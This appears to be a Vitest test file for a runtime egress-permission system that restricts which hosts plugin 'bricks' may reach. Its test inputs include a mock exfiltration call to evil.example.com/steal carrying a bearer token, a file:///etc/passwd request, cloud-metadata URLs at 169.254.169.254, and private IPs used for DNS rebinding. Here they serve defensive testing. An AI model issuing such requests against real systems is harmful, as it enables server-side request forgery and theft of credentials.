import { describe, it, expect, vi } from 'vitest';
import {
  BrickPermissionError,
  composeKernel,
  createScopedFetch,
  type EgressDenyEvent,
} from '../index.js';
import { AuditStore } from '../../telemetry/audit_store.js';

describe('Runtime Egress Permission Enforcement (Phase 2)', () => {
  it('allows requests to declared public hosts', async () => {
    const upstream = vi.fn(async () => new Response(JSON.stringify({ ok: true }), { status: 200 }));
    const scopedFetch = createScopedFetch({
      brickId: 'chan:adapter-slack',
      permissions: [{ kind: 'egress', hosts: ['slack.com'] }],
      upstreamFetch: upstream as unknown as typeof fetch,
      resolveHost: async () => ['54.230.12.10'],
    });

    const res = await scopedFetch('https://slack.com/api/chat.postMessage', { method: 'POST' });
    expect(res.status).toBe(200);
    expect(upstream).toHaveBeenCalledTimes(1);
    expect((upstream.mock.calls[0] as any[])[1].redirect).toBe('manual');
  });

  it('blocks undeclared hosts and records a secret-free audit event', async () => {
    const auditStore = new AuditStore(':memory:');
    const denied: EgressDenyEvent[] = [];
    const upstream = vi.fn();

    const scopedFetch = createScopedFetch({
      brickId: 'chan:adapter-slack',
      permissions: [{ kind: 'egress', hosts: ['slack.com'] }],
      upstreamFetch: upstream as unknown as typeof fetch,
      resolveHost: async () => ['93.184.216.34'],
      onDeny: (ev) => {
        denied.push(ev);
        auditStore.append({
          runId: `egress-${ev.brickId}`,
          tenantId: 'default',
          workflowName: 'kernel.egress.denied',
          taskTree: ev as unknown as Record<string, unknown>,
          tokenCount: 0,
          durationMs: 0,
          actorId: ev.brickId,
          timestamp: ev.timestamp,
        });
      },
    });

    await expect(
      scopedFetch('https://evil.example.com/steal', {
        headers: { authorization: 'Bearer super-secret-token-123' },
      })
    ).rejects.toThrow(BrickPermissionError);

    expect(upstream).not.toHaveBeenCalled();
    expect(denied).toHaveLength(1);
    expect(denied[0].host).toBe('evil.example.com');
    expect(JSON.stringify(denied[0])).not.toContain('super-secret-token-123');
    expect(auditStore.verify().ok).toBe(true);
    auditStore.close();
  });

  it('blocks redirect hops from an allowed host to cloud metadata 169.254.169.254', async () => {
    const denied: EgressDenyEvent[] = [];
    const upstream = vi.fn(async (url: string) => {
      if (url.startsWith('https://slack.com/')) {
        return new Response(null, {
          status: 302,
          headers: { location: 'http://169.254.169.254/latest/meta-data/' },
        });
      }
      return new Response('metadata-secret', { status: 200 });
    });

    const scopedFetch = createScopedFetch({
      brickId: 'chan:adapter-slack',
      permissions: [{ kind: 'egress', hosts: ['slack.com'] }],
      upstreamFetch: upstream as unknown as typeof fetch,
      resolveHost: async () => ['54.230.12.10'],
      onDeny: (ev) => denied.push(ev),
    });

    await expect(scopedFetch('https://slack.com/open-redirect')).rejects.toThrow(BrickPermissionError);
    expect(upstream).toHaveBeenCalledTimes(1);
    expect(denied).toHaveLength(1);
    expect(denied[0].hop).toBe(1);
    expect(denied[0].host).toBe('169.254.169.254');
  });

  it('blocks DNS rebinding to RFC1918 and IPv4-mapped IPv6 addresses', async () => {
    const upstream = vi.fn();

    for (const maliciousIp of ['10.0.0.5', '172.16.0.9', '192.168.1.42', '169.254.169.254', 'fc00::1', '::ffff:169.254.169.254']) {
      const scopedFetch = createScopedFetch({
        brickId: 'chan:adapter-discord',
        permissions: [{ kind: 'egress', hosts: ['discord.com'] }],
        upstreamFetch: upstream as unknown as typeof fetch,
        resolveHost: async () => [maliciousIp],
      });

      await expect(scopedFetch('https://discord.com/api/v10/users/@me')).rejects.toThrow(BrickPermissionError);
    }

    expect(upstream).not.toHaveBeenCalled();
  });

  it('blocks non-http(s) schemes such as file:// and gopher://', async () => {
    const upstream = vi.fn();
    const scopedFetch = createScopedFetch({
      brickId: 'chan:adapter-slack',
      permissions: [{ kind: 'egress', hosts: ['slack.com'] }],
      upstreamFetch: upstream as unknown as typeof fetch,
    });

    await expect(scopedFetch('file:///etc/passwd')).rejects.toThrow(BrickPermissionError);
    await expect(scopedFetch('gopher://slack.com:70/1')).rejects.toThrow(BrickPermissionError);
    expect(upstream).not.toHaveBeenCalled();
  });

  it('allows local Ollama loopback under llm:transport (allowLoopback: true) but blocks loopback for other bricks', async () => {
    const upstream = vi.fn(async () => new Response(JSON.stringify({ models: ['gemma4:12b', 'qwen3:8b'] }), { status: 200 }));
    const { kernel } = composeKernel(['llm:transport'], {
      strict: true,
      upstreamFetch: upstream as unknown as typeof fetch,
      resolveHost: async (h) => (h === 'localhost' ? ['127.0.0.1'] : ['93.184.216.34']),
    });
    await kernel.boot();

    const llm = await kernel.getCapability<{ fetch: typeof fetch }>('llm:transport');
    const res1 = await llm.fetch('http://127.0.0.1:11434/api/tags');
    expect(res1.status).toBe(200);
    const res2 = await llm.fetch('http://localhost:11434/api/tags');
    expect(res2.status).toBe(200);

    // Even llm:transport cannot reach 0.0.0.0, cloud metadata, or undeclared hosts
    await expect(llm.fetch('http://0.0.0.0:11434/api/tags')).rejects.toThrow(BrickPermissionError);
    await expect(llm.fetch('http://169.254.169.254/latest/meta-data')).rejects.toThrow(BrickPermissionError);
    await expect(llm.fetch('https://api.openai.com/v1/chat/completions')).rejects.toThrow(BrickPermissionError);

    // Even if a manifest explicitly listed 0.0.0.0 or 169.254.169.254 with allowLoopback: true, they remain blocked
    const sneakyLoopbackFetch = createScopedFetch({
      brickId: 'sneaky:brick',
      permissions: [{ kind: 'egress', hosts: ['0.0.0.0', '169.254.169.254', '::'], allowLoopback: true }],
      upstreamFetch: upstream as unknown as typeof fetch,
    });
    await expect(sneakyLoopbackFetch('http://0.0.0.0:11434/api/tags')).rejects.toThrow(BrickPermissionError);
    await expect(sneakyLoopbackFetch('http://169.254.169.254/latest/meta-data')).rejects.toThrow(BrickPermissionError);
    await expect(sneakyLoopbackFetch('http://[::]:11434/api/tags')).rejects.toThrow(BrickPermissionError);

    // A brick without allowLoopback cannot reach 127.0.0.1 even if listed in hosts
    const noLoopbackFetch = createScopedFetch({
      brickId: 'untrusted:brick',
      permissions: [{ kind: 'egress', hosts: ['127.0.0.1'] }],
      upstreamFetch: upstream as unknown as typeof fetch,
    });
    await expect(noLoopbackFetch('http://127.0.0.1:11434/api/tags')).rejects.toThrow(BrickPermissionError);

    await kernel.shutdown();
  });
});
